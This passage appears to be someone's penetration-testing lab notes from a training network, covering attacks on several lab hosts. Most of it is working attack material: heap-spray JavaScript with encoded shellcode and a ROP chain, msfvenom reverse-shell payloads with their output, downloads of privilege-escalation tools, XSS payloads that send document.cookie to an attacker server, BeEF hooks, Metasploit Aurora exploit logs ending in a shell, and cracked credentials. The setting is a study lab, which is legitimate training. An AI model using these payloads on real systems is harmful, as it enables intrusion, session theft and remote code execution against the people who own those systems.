268%u0000%u5800%u006a%u056a%ue389%uc931%u80cd%uc085%ubd79%u
27eb%u07b2%u00b9%u0010%u8900%uc1e3%u0ceb%ue3c1%ub00c%ucd7d%
u8580%u78c0%u5b10%ue189%ub699%ub00c%ucd03%u8580%u78c0%uff02%
ub8e1%u0001%u0000%u01bb%u0000%ucd00%u4180"); sizechunk=0x1000;
chunk=""; for(i=0;i<sizechunk;i++){ chunk+=unescape("%u9090%u9090"); }
chunk=chunk.substring(0,(sizechunk-shellcode.length)); testarray=new Array();
for(i=0;i<25000;i++){ testarray[i]=chunk+shellcode; }
ropchain=unescape("%uf768%u0816%u0c0c%u0c0c%u0000%u0c0c%u1000%u
0000%u0007%u0000%u0031%u0000%uffff%uffff%u0000%u0000");
sizechunk2=0x1000; chunk2=""; for(i=0;i<sizechunk2;i++){
chunk2+=unescape("%u5a70%u0805"); }
chunk2=chunk2.substring(0,(sizechunk2-ropchain.length)); testarray2=new
Array(); for(i=0;i<25000;i++){ testarray2[i]=chunk2+ropchain; }
nativeHelper.apply({"x" : 0x836e204},
["A"+"\x26\x18\x35\x08"+"MongoSploit!"+"\x58\x71\x45\x08"+"sthack is a
nice place to
be"+"\x6c\x5a\x05\x08"+"\x20\x20\x20\x20"+"\x58\x71\x45\x08"]);};var
foo='bar


After inserting the above code we ran out listener and we had a shell!

To get privilege escalation it was very easy I ran the below python on the
machine and it just told me which one and I picked the one that was
recommended. Very interesting that the package contained multiple kernel
exploits!
Also run the linux priv-sec checker :

wget http://10.11.0.72:8080/unix-privesc-check

## Page 345

https://github.com/spencerdodd/kernelpop
Downloaded it

wget http://10.11.0.72:8080/kernelpop-master.zip

It was vulnerable to dirty cow

//commands for kernal pop
python kernelpop.py -e CVE20165195_32

## Page 346

msfvenom -p linux/x86/meterpreter/reverse_tcp LHOST=10.11.0.72
LPORT=443 -f js_le
No platform was selected, choosing Msf::Module::Platform::Linux from the
payload
No Arch selected, selecting Arch: x86 from the payload
No encoder or badchars specified, outputting raw payload
Payload size: 123 bytes
Final size of js_le file: 372 bytes
%u0a6a%u315e%uf7db%u53e3%u5343%u026a%u66b0%ue189%u80cd%u5b9
7%u0a68%u000b%u6848%u0002%ubb01%ue189%u666a%u5058%u5751%ue1
89%ucd43%u8580%u79c0%u4e19%u3d74%ua268%u0000%u5800%u006a%u0
56a%ue389%uc931%u80cd%uc085%ubd79%u27eb%u07b2%u00b9%u0010%u
8900%uc1e3%u0ceb%ue3c1%ub00c%ucd7d%u8580%u78c0%u5b10%ue189%u
b699%ub00c%ucd03%u8580%u78c0%uff02%ub8e1%u0001%u0000%u01bb%u
0000%ucd00%u4180

## Page 347

jeff
01 May 2018
17:54




IP 10.11.1.223
Not shown: 987 closed ports
Reason: 987 resets
PORT      STATE SERVICE       REASON        VERSION
80/tcp open http         syn-ack ttl 128 Apache httpd 2.2.14 (DAV/2
mod_ssl/2.2.14 OpenSSL/0.9.8l mod_autoindex_color PHP/5.3.1 mod_apreq2-
20090110/2.7.1 mod_perl/2.0.4 Perl/v5.10.1)


135/tcp open msrpc            syn-ack ttl 128 Microsoft Windows RPC
139/tcp open netbios-ssn       syn-ack ttl 128 Microsoft Windows netbios-ssn
443/tcp open ssl/http     syn-ack ttl 128 Apache httpd 2.2.14 ((Win32)
DAV/2 mod_ssl/2.2.14 OpenSSL/0.9.8l
mod_autoindex_color PHP/5.3.1 mod_apreq2-20090110/2.7.1 mod_perl/2.0.4
Perl/v5.10.1)


445/tcp open microsoft-ds     syn-ack ttl 128 Microsoft Windows Server
2008 R2 microsoft-ds (workgroup: WORKGROUP)


3306/tcp open mysql?           syn-ack ttl 128
3389/tcp open ssl/ms-wbt-server? syn-ack ttl 128
49152/tcp open msrpc           syn-ack ttl 128 Microsoft Windows RPC
49153/tcp open msrpc           syn-ack ttl 128 Microsoft Windows RPC
49154/tcp open msrpc           syn-ack ttl 128 Microsoft Windows RPC
49155/tcp open msrpc           syn-ack ttl 128 Microsoft Windows RPC
49156/tcp open msrpc           syn-ack ttl 128 Microsoft Windows RPC

## Page 348

49157/tcp open msrpc               syn-ack ttl 128 Microsoft Windows RPC
MAC Address: 00:50:56:89:46:93 (VMware)
Service Info: Hosts: localhost, JEFF; OS: Windows; CPE:
cpe:/o:microsoft:windows, cpe:/o:microsoft:windows_server_2008:r2



//udp


PORT     STATE       SERVICE      VERSION
137/udp open           netbios-ns Microsoft Windows netbios-ns (workgroup:
WORKGROUP)
138/udp open|filtered netbios-dgm
500/udp open|filtered isakmp
4500/udp open|filtered nat-t-ike
5355/udp open|filtered llmnr
MAC Address: 00:50:56:89:46:93 (VMware)
Service Info: Host: JEFF; OS: Windows; CPE: cpe:/o:microsoft:windows




//Apache services might be XAMPP1.7.3


so the 443 just gives a xml error


the port 80 provides a login page and uses php PHP/5.3.1
flatfilelogin ?


There is a exploit for the flatfile :


https://10.11.1.223/flatfilelogin/userlist.txt

## Page 349

43cc1406555a57043b2730e6fda3a9e41 admin
5f4dcc3b5aa765d61d8327deb882cf99


43cc1406555a57043b2730e6fda3a9e41 admin
minus the 1
coffeelover



so i manage to login :



Niky: Hello, please leave me a message on this board. I monitor this page
frequently and will reply as soon as it is possible. Your messages will be deleted
from the board after I have viewed it and every time you log in (due to privacy
settings). Attention Jeff: I have changed my IP to 10.1.1.224 Thank you for the
suggestion.



****************************************
//the forum using shoutbox 1.0


//fails , only one vuln


http://www.example.com/shoutbox.php?root=http://www.example2.com?cm
d=id


http://www.example.com/shoutbox.php?root=http://10.11.0.72:8000


***********
the working vuln is :

## Page 350

'">><script>alert('XSS skh')</script>




a xss that gives shell


//so the arp request states that 251 is wanting to know the mac address of 224
so it can send messages
5434 262.687939579 Vmware_89:1f:3a Broadcast ARP 60 Who has
10.2.2.224? Tell 10.11.1.251




********attempt 1 to get shell***



<img src= x onerror=alert("xsspopup"!)> ---foucs




<img src="javascript:alert('xss');">

## Page 351

the alrt can be changed ro something else ?




<img src="http://10.11.0.72:8000">


<script src=http://10.11.0.72:8000/shell.jsp"></script>




************result ***********************
so the server does reach out to me !!!!


try different things using iframe src



<iframe SRC=<img src="http://10.11.0.162:8080/XYX5g3d" height = "110" width
="110"></iframe>


<img src="http://10.11.0.162:8000">


The above work, log :


10.11.1.251 - - [01/May/2018 16:39:33] "GET / HTTP/1.1" 200 -
10.11.1.251 - - [01/May/2018 16:41:44] "GET / HTTP/1.1" 200 -



********demo :


<img src="http://10.11.0.72:3000/hook.js">

## Page 352

http://10.11.0.72:3000/hook.js



//does reach out but very slow.. and doesnt run the jsp shell . try diff payload


<img src="http://10.11.0.72:8000/shell1.jsp">

http://10.11.0.162:8081/ehw0xjBCWq2pLv


<img src="http://10.11.0.162:8000">

<img src="http://10.11.0.1




http://10.11.0.162:8080/yjNvz8LdJwALEq
<img src="http://10.11.0.162:8080/yjNvz8LdJwALEq">
http://10.11.0.162:8080/SmtW8Yj


logs :


10.11.0.72 - - [01/May/2018 17:03:46] "GET /shell.jsp HTTP/1.1" 200 -


10.11.0.72 - - [01/May/2018 17:06:07] "GET / HTTP/1.1" 200 -


10.11.1.251 - - [01/May/2018 17:06:11] "GET /shell.jsp HTTP/1.1" 200 -
NICKY!



this will get the username and password in the cookies as a pop up .. so how
can i see that .. So the cookie does work


<img src="asdf" onerror="alert(document.cookie)"/>

## Page 353

try it :
<IMG
SRC="http://www.thesiteyouareon.com/somecommand.php?somevariables=
maliciouscode">



<IMG SRC="http://10.11.0.72:8000/somevariables=maliciouscode">


Charley Celice, [01.05.18 17:46]

document.write('<img src="http://10.11.0.162:8000/holla1.php?cookie=' + document.
document.write(<img src="http://10.11.0.162:8000/holla1.gif?cookie='+document.cookie+'"
/>')


document.write('<img src="http://10.11.0.162:8000/holla1.php?cookie=' +
document.cookie + ' " />')

<script> new image
().src="http://10.11.0.162:8000/holla1.php?"+document.cookie;</script>

Injecting javascript code in a page so when the navigator of another client
encounter it I they will be executed by the client. The


Javascript:img=new
Image();img.src="http://tools.lanmaster53.com/monster.php?cookie="+documen
t.cookie;

From <https://www.lanmaster53.com/2011/05/13/stealth-cookie-stealing-new-xss-technique/>




From <https://security.stackexchange.com/questions/49185/xss-cookie-stealing-without-redirecting-to-another-
page?utm_medium=organic&utm_source=google_rich_qa&utm_campaign=google_rich_qa>

## Page 354

Tried this last :


<script> document.location='http://10.11.0.162:8000/holla1.php?c='+document.cookie; </script>




It WORKED IT SHOWED MY COOKIE BUT NICKY HAS NO COOKIE TO SHOW

## Page 355

so basically it will reach out to my server and get the gif and it will display the
cookies in the logs,


try to get her to reach out to identify her browser so you can exploit t




works as well.


//sean keeps putting this script in and I have tried to ineject the same but
nothing is displayed changed the width and height to be bigger.
ng>sean:</strong>&nbsp;<iframe SRC="http://10.1.1.246/" height = "100"
width ="110"></iframe>
</p>


/




<iframe SRC="http://10.1.1.224/" height = "0" width ="0"></iframe>


<Img src = x onerror = "http://10.11.0.72:3000/hook.js: window.onerror =
alert; throw XSS">




//beef hook



<script type=text/javascript src=http://10.11.0.72:3000/hook.js ></script>

## Page 356

<script src="http://10.11.0.72:3000/hook.js"></script>


<SCRIPT SRC=http://10.11.0.72:3000/hook.js< B >



//to see if it touches our server


<script>window.location="http://10.11.0.72:8000"</script>



<html>


<head>


<iframe src="http://10.11.0.72:8000/php-reverse-shell.php ></iframe>
</head>


</html>



<iframe src="http://10.11.0.72:8000/php-reverse-shell.php ></iframe>


**************
The xammp has a /phpmyadmin page


so we know the application running is xampp which has mysql , php and ftp
and other services all in one, maybe look at xampp on linux ? to see how it is
installed.

## Page 357

****************


we need phpmyadmin bypass
there are multiple xampp exploits :


1) Title: XAMPP 3.2.1 & phpMyAdmin 4.1.6 <= multiple vulnerabilities
2) metasploit module webdav upload files :
/webdav/ check it out for other enumeration




demo for tomorrow : http://172.26.111.114/dvwa/index.php


nikto results :



a lot of false postivits


but the working ones :


/phpmyadmin/changelog.php



//logs that shows NICKYS machine.


127.0.0.1 - - [01/May/2018 15:35:57] "GET / HTTP/1.1" 200 -


ERROR:root:Host: 10.11.0.162:8000
User-Agent: Mozilla/5.0 (X11; Linux i686; rv:52.0) Gecko/20100101
Firefox/52.0

## Page 358

Accept: */*
Accept-Language: en-US,en;q=0.5
Accept-Encoding: gzip, deflate
Referer: http://10.11.1.223/flatfilelogin/shout.php
Connection: keep-alive


10.11.0.162 - - [01/May/2018 15:39:12] "GET / HTTP/1.1" 200 -

ERROR:root:Accept: */*
Referer: http://10.1.1.223/flatfilelogin/shout.php
Accept-Language: en-us
Accept-Encoding: gzip, deflate
User-Agent: Mozilla/4.0 (compatible; MSIE 6.0; Windows NT 5.1; SV1)
Host: 10.11.0.162:8000
Connection: Keep-Alive

10.11.1.251 - - [01/May/2018 15:40:12] "GET / HTTP/1.1" 200 -




[*] Server started.
[*] Gathering target information for 10.11.0.162
[*] Sending HTML response to 10.11.0.162
[*] Gathering target information for 10.11.1.251
[*] Sending HTML response to 10.11.1.251

<img src="http://10.11.0.162:8080/

<img src="http://10.11.0.162:8080/LJP1Cp">


<img src="http://10.11.0.162:8080/PTbdKK">


So after that trywindows/meterpreter/reverse_http

I did and it connects back like a charm without any issues , so port 80 is our
port to attack! But makde sure is fully encoded

## Page 359

http://10.11.0.162:80 handling request from 10.11.1.251; (UUID: cunb7ojs)
Unknown request to with UA 'Mozilla/4.0 (compatible; MSIE 6.0; Windows NT
5.1; SV1)'
[*] 10.11.1.251 ms10_002_aurora - Sending MS10-002 Microsoft Internet
Explorer "Aurora" Memory Corruption




Recent efforts


] Server started.
[*] Started bind handler
msf exploit(windows/browser/ms10_002_aurora) > [*] 10.11.0.162
ms10_002_aurora - Sending MS10-002 Microsoft Internet Explorer "Aurora"
Memory Corruption

msf exploit(windows/browser/ms10_002_aurora) >
[*] 10.11.1.251 ms10_002_aurora - Sending MS10-002 Microsoft Internet
Explorer "Aurora" Memory Corruption
[*] Started bind handler
[!] StageEncoder failed, falling back to no encoding
[*] Sending encoded stage (179779 bytes) to 10.11.1.251
[!] StageEncoder failed, falling back to no encoding
[*] Sending encoded stage (179779 bytes) to 10.11.0.162
[*] Meterpreter session 2 opened (10.11.0.162:35607 -> 10.11.0.162:22) at
2018-05-03 16:36:51 -0400

msf exploit(windows/browser/ms10_002_aurora) > sessions




<img src="http://10.11.0.162:800/MGlvTv4wsxm">

## Page 360

name = "10.11.0.162"
socket.gethostbyname(name)
http://10.11.0.162:8080/haYLklQN

this exploit :

(windows/browser/ms10_002_aurora)


msfvenom -p windows/shell_reverse_tcp LHOST=10.11.0.162 LPORT=22
EXITFUNC=process -b "\x00" -f js_le




%uf9bd%u4c45%udb8f%ud9c7%u2474%u5af4%uc931%u52b1%u6a31%u8312
%u04c2%u9303%uae4b%u9f7a%uacbc%u5f85%ud13d%uba0c%ud10c%ucf6b
%ue13f%u9df8%u8ab3%u35ad%ufe47%u3a79%ub5e0%u755f%ue6f1%u149c
%uf571%uf6f0%u3648%uf705%u2b8d%ua5e4%u2746%u595b%u7de2%ud260
%u90b8%u07e0%u9208%u96c1%ucd02%u19c1%u65c6%u0148%u430b%uba0
2%u3fff%u6a95%uc0ce%u533a%u32fe%u9442%uad39%uec31%u5039%u2b42
%u8e43%uafc7%u45e3%u0b7f%u8915%ud8e6%u6619%u866c%u793d%ubda1
%uf23a%u1144%u40cb%ub563%u1397%uec0a%uf57d%uee33%uaadd%u6591
%ubff3%u24ab%u0c9c%ud686%u1b5c%ua591%u846e%u2109%u4dc3%ub694
%u6424%u2860%u87db%u6191%ud318%u19c1%u5c89%ud98a%u8936%u891
d%u6298%u79de%ud359%u93b6%u0c56%u9ca6%u25bc%u674d%u4057%u67
99%u3c05%u679f%uab49%u8116%uc323%u1a7e%u7adc%ud0db%u827d%u9
df1%u08be%u62f6%uf970%u7073%u09e5%u2ace%u16a0%u42e4%u842e%u9
263%ub539%uc53b%u0b6e%u8332%u3282%ub1ec%ua25e%u71d7%u1785%u
78d9%u2348%u6afd%uac94%udeb9%ufb48%u8817%u552e%u62d6%u0af9%u
e2b0%u617c%u7403%uac81%u98f5%u1930%ua740%ucdfd%ud044%u6de3%u
0baa%u9ea0%u11e1%u3681%uc0ac%u5a93%u3f4f%u62d7%ub5cc%u90a8%u
bccc%uddad%u2d4a%u4edc%u513f%u6e73%u416a


//exploit

https://github.com/jivoi/pentest/blob/master/exploit_win/ms10-002-
aurora.py

## Page 361

root@kali:~/Documents/jeff# msfvenom -p windows/shell_reverse_tcp
LHOST=10.11.0.162 LPORT=22 EXITFUNC=process -b "\x00" -f js_le
No platform was selected, choosing Msf::Module::Platform::Windows from the
payload
No Arch selected, selecting Arch: x86 from the payload
Found 10 compatible encoders
Attempting to encode payload with 1 iterations of x86/shikata_ga_nai
x86/shikata_ga_nai succeeded with size 351 (iteration=0)
x86/shikata_ga_nai chosen with final size 351
Payload size: 351 bytes
Final size of js_le file: 1056 bytes
%uf9bd%u4c45%udb8f%ud9c7%u2474%u5af4%uc931%u52b1%u6a31%u8312
%u04c2%u9303%uae4b%u9f7a%uacbc%u5f85%ud13d%uba0c%ud10c%ucf6b
%ue13f%u9df8%u8ab3%u35ad%ufe47%u3a79%ub5e0%u755f%ue6f1%u149c
%uf571%uf6f0%u3648%uf705%u2b8d%ua5e4%u2746%u595b%u7de2%ud260
%u90b8%u07e0%u9208%u96c1%ucd02%u19c1%u65c6%u0148%u430b%uba0
2%u3fff%u6a95%uc0ce%u533a%u32fe%u9442%uad39%uec31%u5039%u2b42
%u8e43%uafc7%u45e3%u0b7f%u8915%ud8e6%u6619%u866c%u793d%ubda1
%uf23a%u1144%u40cb%ub563%u1397%uec0a%uf57d%uee33%uaadd%u6591
%ubff3%u24ab%u0c9c%ud686%u1b5c%ua591%u846e%u2109%u4dc3%ub694
%u6424%u2860%u87db%u6191%ud318%u19c1%u5c89%ud98a%u8936%u891
d%u6298%u79de%ud359%u93b6%u0c56%u9ca6%u25bc%u674d%u4057%u67
99%u3c05%u679f%uab49%u8116%uc323%u1a7e%u7adc%ud0db%u827d%u9
df1%u08be%u62f6%uf970%u7073%u09e5%u2ace%u16a0%u42e4%u842e%u9
263%ub539%uc53b%u0b6e%u8332%u3282%ub1ec%ua25e%u71d7%u1785%u
78d9%u2348%u6afd%uac94%udeb9%ufb48%u8817%u552e%u62d6%u0af9%u
e2b0%u617c%u7403%uac81%u98f5%u1930%ua740%ucdfd%ud044%u6de3%u
0baa%u9ea0%u11e1%u3681%uc0ac%u5a93%u3f4f%u62d7%ub5cc%u90a8%u
bccc%uddad%u2d4a%u4edc%u513f%u6e73%u416a


root@kali:~/Documents/jeff# gedit auora.py
^C
root@kali:~/Documents/jeff# gedit auora.py
root@kali:~/Documents/jeff# python 8000
python: can't open file '8000': [Errno 2] No such file or directory
root@kali:~/Documents/jeff# python auora.py 8000

## Page 362

[-] Web server is running at http://127.0.1.1:8000/

[-] Incoming connection from 10.11.0.162
[-] Sending exploit to 10.11.0.162 ...
[-] Exploit sent to 10.11.0.162


[-] Incoming connection from 10.11.0.162
[-] Sending exploit to 10.11.0.162 ...
[-] Exploit sent to 10.11.0.162


[-] Incoming connection from 10.11.1.251
[-] Sending exploit to 10.11.1.251 ...
[-] Exploit sent to 10.11.1.251



to see the user agent


https://developers.whatismybrowser.com/useragents/parse/#parse-useragent



Try staged payload and non staged

Also rest nicky and jeff before explit




OSVDB-119:

## Page 363

+ OSVDB-3092: /phpmyadmin/ChangeLog: phpMyAdmin is for managing
MySQL databases, and should be protected or limited to authorized hosts.
- STATUS: Completed 3050 requests (~44% complete, 23.7 minutes left):
currently in plugin 'Nikto Tests'
- STATUS: Running average: 100 requests: 0.38599 sec, 10 requests: 0.3695
sec.
+ OSVDB-3268: /icons/: Directory indexing found.
+ OSVDB-3268:
///////////////////////////////////////////////////////////////////////////////////
///////////////////////////////////////////////////////////////////////////////////
///////////////////////////////////////////////////////////////////////////////////
//////: Directory indexing found.
+ OSVDB-3288:
///////////////////////////////////////////////////////////////////////////////////
///////////////////////////////////////////////////////////////////////////////////
///////////////////////////////////////////////////////////////////////////////////
//////: Abyss 1.03 reveals directory listing when /'s are requested.
+ OSVDB-3268: /?pattern=/etc/*&sort=name: Directory indexing found.
+ OSVDB-562: /server-info: This gives a lot of Apache information. Comment
out appropriate line in httpd.conf or restrict access to allowed hosts.
+ OSVDB-3268: /?D=A: Directory indexing found.
+ OSVDB-3268: /?N=D: Directory indexing found.
+ OSVDB-3268: /?S=A: Directory indexing found.
+ OSVDB-3268: /?M=A: Directory indexing found.
+ OSVDB-3268: /?\"><script>alert('Vulnerable');</script>: Directory indexing
found.




I.T network
17 May 2018
16:27

## Page 364

26 April 2018
14:36




GET /yCerUxIC HTTP/1.1
Accept: */*
Referer: http://10.1.1.223/flatfilelogin/shout.php
Accept-Language: en-us
Accept-Encoding: gzip, deflate
User-Agent: Mozilla/4.0 (compatible; MSIE 6.0; Windows NT 5.1; SV1)
Host: 10.11.0.72:8080
Connection: Keep-Alive



HTTP/1.1 302 Moved

## Page 365

Content-Type: text/html
Location: /yCerUxIC?yIeHVGzKidhNQCW
Connection: Keep-Alive
Server: Apache
Content-Length: 0



GET /yCerUxIC?yIeHVGzKidhNQCW HTTP/1.1
Accept: */*
Referer: http://10.1.1.223/flatfilelogin/shout.php
Accept-Language: en-us
Accept-Encoding: gzip, deflate
User-Agent: Mozilla/4.0 (compatible; MSIE 6.0; Windows NT 5.1; SV1)
Host: 10.11.0.72:8080
Connection: Keep-Alive



HTTP/1.1 200 OK
Content-Type: text/html
Pragma: no-cache
Connection: Keep-Alive
Server: Apache
Content-Length: 12591



<!DOCTYPE HTML PUBLIC "-//W3C//DTD HTML 4.0//EN">
<html>
<head>
<script>
var AdgSRaFrrJNIEPZLzogjdIGN =
'0f2817683835112418071d0d151927011e2f181c2109223a02210510121c1c200a2b10322926063d2
21d343722300e0f3e1a2c360e02113814053a153a10090322152b2d07201c06253b3f341f15011f110
8210d312c2f172a3130302d2c241d3d06040248737161143604280d181358701f051a6e180112201d
0d221e131f2c251711063013245974452633305a0a1b160937796a6c1f2617687e2e5a764954536e38
636b59785678667c5a22424f4135180112201d0d221e131f2c25171106301324222038686b671e240a
11052b3f37791a3b002922223f270c090d20256b390b220a393532390f331410191b131d1f3a0c1b30
0e310a382f0d273e20110c1a08270f0d292e1d1121093b351b120520232317201f10262b173d08232b
1803261233323f110c2518210a1e2f3b0f2c03031b0d00022137192725230e2825306e41022b21311a
39291f2d2c0204253e322a391733270c6d33183d04686b67582823264a752c35360b6923182e37081
a24222b013f0e072c3023242f002e082531123814012f12010906767a5a251c080475272225590a2a1
202311702222722140b2831290f35011d3d39012b02021b3415050d3c0b1903021422012638081e19
162a10102b3b2e2811003e071e010c0e3d1b3c2d25222d040d0e18213e161c0b23311e2c26296b544

## Page 366

4062b2663160b3b04317e6e413d0816481c1a12111e3c322507343e1c2b3239261d302f0938303e20
2f163c2f1d0c181926110c382a0a3d22203a0e34102f290211150403291f2b110d2b44556e242d320a2
a0438337c1c3e07071c273e2d772004331e390f282a3a152d3700100512300d1033141e11050e292f3
70a11322f161218111c1f210e090f1c20243b331f2f2437393a2b1d200724292f031e12607f3c0c2a1b4
42f2036240d3a2b160b002d1d06213e2f1e342a253719103c210911073834102237340d1338232417
001f2f1a262239001a3d2d281f3c2e2b2a23030c073915101031210904202628132b10487371111c28
0f023d012a2b382d332a18002b1b0a31153903310c2305132e3735151f1c0f10391905112e33150f1e
29222f380f09053026332702222a667164720c7d002e63620f7f59500d6b247a614078403d627f4e7c4
c115c2c6871720c705c7c61620f2d5c50096b247a604d71403d6f714e294c11517d6525720c7d037b30
620f780f020b6b2425624079403d62214e7c4c11517c6571720c705c2e63620f7f5e5d0e6b247a61407
f403d62254e2d4c115c7e6573720c705c2e6f620f7258500d6b2477674071403d627743734c115c7765
26720c2d537134620f725a02516b247a674d28403d62744e7d4c115c796274720c2f5c7c64620f7f5f5
d0e6b247a654d7e403d302343794c115c7f6325720c7d047c67620f7f0b020c6b247a6e4d7b403d6f74
1c2f4c115c766525720c70577130620f7f5e5d5b6b247760402f403d62264e2e4c115c2f6325720c2d5
37134620f2d0d005e6b2477614078403d647043294c1151763776720c7a527c6e620f7f5e50516b242
7614d28403d307e4e7c4c115c786871720c7d007c37620f2d0a570e6b24256f4a2f403d6f774e7c4c11
5c7f6374720c7d557c67620f2d0a505f6b247a314a2f403d65704e7c4c115c286521720c2f5d7c64620f
7f5a025d6b247a6f4d7e403d32714e724c11517e3776720c70552e35620f2d5050506b247a604d2f40
3d62214e734c11517f6575720c7d5c2e6f620f725f560e6b2477654a2f403d62704e724c115a7965257
20c70077a61620f795e50586b247767407f403d6570492d4c115c2b6522720c7d527c64620f7f58025d
6b24256f4d7f403d32714e7c4c115c776374720c7d547b30620f72595d5e6b2425341f7c403d3024482
d4c115a283727720c7d567c34620f780f50096b242562402f403d62214e7a4c115a28377a720c7d532e
6e620f2d5c50596b247767402b403d6f76437c4c11512c6526720c7d5d2e63620f795e5d5a6b247a6e
1f2d403d307f4e2a4c115c786225720c70567c67620f720b5d5e6b2470314d79403d6f7e1c7e4c115a2
86274720c7a527166620f2f5f5d5a6b2470314d7b403d6521497c4c110e2a6522720c7d002e32620f7f
5b565f6b24776e4d2c403d627e1c734c115c2b6225720c70077160620f7350020c6b24276e1c7c403d
327e1f724c110e7a6676720c7c567d34620f7f5051516b24776e4d70403d62744e724c115c7d657072
0c7d567c65620f7e58505b6b2476614c28403d637f4f7f4c115b7e6270720c7c5d7d60620f7f58575c6b
2470674c79403d65744e7a4c115c76657b720c7d547b66620f785957586b2477654d78403d62764e7
a4c115d7a6571720c7d547c67620f785b51596b2477654d78403d627549794c115b7e6571720c7d577
c64620f7e5951506b2477664a71403d62264e784c115c776522720c7c547c32620f7f5d51506b247063
4d7f403d65754e284c115c286521720c7d037c34620f7f0a500a6b24776f4d28403d63754e2f4c115b7
e6270720c7a557d65620f7e59575d6b2476674d7a403d657e4e294c115b7b6527720c7c547b60620f7
e5950516b2476634d7a403d62254e284c115d7e6473720c7c557b60620f7f0b500b6b2477654c78403
d62244e7f4c115c2c6520720c7a577d60620f785d505a6b2477354d2a403d627549784c115b7664727
20c7d037c62620f785e57506b2477364a79403d63714e7c4c115b7f6473720c7d037c34620f7f0a500d
6b2477344c7e403d65764f7e4c115c2d6270720c7a577d65620f7f0a515e6b2476674d7e403d63764f7
24c115c28647b720c7d017d62620f7858505b6b2477604d71403d63754e294c115c7c6521720c7a577
c60620f7f5e57596b2477354d2a403d65754e7d4c115d7e6277720c7d077c35620f7e0857596b24773
44d7e403d62254e284c115c2d6473720c7a547d64620f7e51575a6b2470644d2d403d657f4e7c4c115
d7f6476720c7c547c6e620f7858575e6b2477354d2a403d627e4f7a4c115d7e6274720c7c547b63620f
7f5a57516b2477354d2a403d627e497b4c115d766577720c7a567c32620f7f08575f6b24766e4c78403
d62254e284c115d7a6475720c7d077c35620f7e58575d6b2477614d70403d6576497b4c115c286521
720c7d067c33620f7e5857516b2477314d71403d62234e7f4c115b7f6270720c7c527b6f620f7e51505
e6b2476674d2b403d62724e784c115d786522720c7c567c63620f7f0d505b6b24766f4c28403d62254
e7c4c115c2a6270720c7d517c60620f785c515c6b2470634d2d403d657f4f7d4c115c2c6520720c7a5d
7d60620f785d51596b2470664c7a403d63744e734c115b786276720c7d077c35620f7f0a515c6b2477
354a79403d62254e284c115b766275720c7d067d63620f7858505b6b2470644d2c403d62254e284c1
15b7a6470720c7d077c35620f7858575b6b2476674c71403d637e4e2f4c115d7a6272720c7d517d606
20f7f5d575e6b2477354c78403d62254f7a4c115d7f6270720c7c5c7b66620f7f0857596b2470664c7f4
03d62214e294c115d7e6521720c7d037b67620f7f0f57596b2477364a78403d62254e284c115b7c627

## Page 367

1720c7d077c37620f7f0d500b6b2477334c78403d657f4f7e4c115b7d6273720c7c577c60620f7e5957
5d6b2476674a7c403d637f49784c115b796277720c7c567b64620f7e5b505e6b2477314a78403d6573
4f7d4c115b766276720c7d067b66620f7e5e575a6b2476614d7e403d65704e784c115c286521720c7a
507c33620f7e51500d6b2476674d2a403d65764e784c115d7e6276720c7c557d63620f7e50515f6b24
77634d71403d63734f7b4c115d7e6473720c7c5d7c65620f7f50505e6b2470674d2b403d622549794c
115d7e6276720c7d037c34620f7f5c51516b2477364c7b403d62264f7f4c115b766476720c7d047b626
20f7f0b515c6b2476674c7c403d657f497c4c115c766571720c7c577c63620f7859515b6b2476664c7c4
03d62254e2d4c115b776521720c7a537c32620f7859515e6b2476674c79403d65774e7d4c115b7e627
5720c7c557d67620f7859575e6b2476674c78403d65774f7d4c115c766271720c7d047c37620f7f0f57
5c6b2477314a70403d65774e2f4c115c286521720c7d507c6f620f785e51096b2476364d7a403d6577
4e794c115c786272720c7d527d67620f7f51515a6b24706e4c28403d63724e2d4c115d7a6471720c7c
547d65620f7f0f500a6b2476624a71403d65724e294c115d7e627a720c7c517b64620f7e08575d6b24
77314d2b403d62224f7b4c115c766577720c7d507b65620f7f0a50096b24776f4c28403d65764e7e4c1
15b7e6470720c7c557c63620f7859575b6b2477364a7b403d63774f7e4c115d2f6270720c7d517b626
20f7e5f51586b2470604d7f403d637f4e784c115b7c6470720c7a5c7c33620f7e5157516b2477314a78
403d62214e294c115d7b657b720c7c567c32620f7e5150096b2470674d7a403d62224f784c115c7864
74720c7d077c35620f785f51586b2477364c7b403d65774f7c4c115b766476720c7a557d65620f7e595
05c6b2476674d7c403d6377497e4c115d786473720c7d047d64620f7e59575d6b24776f4a7b403d657
f497d4c115b7a647a720c7d567d67620f785c500c6b2477314d2b403d63724f734c115b7d6522720c7
a567d60620f7f08575a6b2476674d7c403d6571497d4c115c7d6472720c7d527d67620f7e51505b6b2
477654c7d403d627e4f724c115c76647b720c7d037d67620f7f0f500a6b2476624c71403d62744e284c
115d766522720c7c557d63620f7f0d515b6b2477654a7f403d657f4f7d4c115c766271720c7c557d636
20f7e5957596b2470674d7a403d65774e784c115d2f6470720c7a557d65620f7859505e6b24766f4d7
a403d62254f7f4c115c286475720c7d037d62620f785951586b2477314d2b403d637249734c115c796
472720c7c5d7b65620f785c505c6b2477324d7b403d62234f7b4c115b7f6276720c7d037c34620f785c
500d6b2477324a78403d62224f7a4c115c286521720c7d067d62620f7e5d515f6b24776e4d28403d63
764e794c115c286521720c7d037c34620f7f0f500a6b2476664d7c403d62744f734c115c776475720c7
c537c6f620f7f5c515b6b2477604d71403d627449734c115c2c6525720c7a557c35620f785c57506b24
77654d2c403d6271497a4c115d2f6470720c7c557b63620f785a575e6b2477314d2b403d62724e724c
115c7f65727050721329246731331b090719360a35080c31122c350f072611320d3d332537251d263b
2a2f291821070a1f333e3e330e3f3d2b16011003121b170e1823311d3f07373d3c2825243b29391d3a
1f04686b67280038220f3b062e060a0d320a001612071a1c183f0435211125120e2f232c030c221d3f1
e013c1c13142f063f1b332822040337221e1522230a7e67586e4b44436e7336755962456a66655a604
9460b6c7168775b7947687d67582f4b44436e7366225b694e687477586b42444a2d73637c596b556a
766c5a690d4648676a2738593245032e3517243e03212c2006032333173d1a080f112a08183c1f2f2f1
724081d34363f242d2a182716393c0e2209241c3e1d313c2225010b3b2f0e18150f21063b071c1c120
4121536596258681d3f082606330f073332122d131f3a230b353e3327043e230d3b0127082503250b0
e0620263e38042d123e0e243a0d032c13312e031e192f013e343811303b0a251110341b0001186918
68212f13270c4c480529313a161e020134363f1f331e1a3b1d0c22230a0938240916330709051b3332
12160d2b383f0000201e0f04221b3a30031c2305191d02331e351809260216353c1d321c042c2a4708
0d2036373f597545782e234a7b595448676a25380b694d3a242117121a1338201c223c0c2236113b2
a1c09052c123b3c2403003c0c05032d171a060f263e1a2c1509331d3a210a222624201c061b250e160
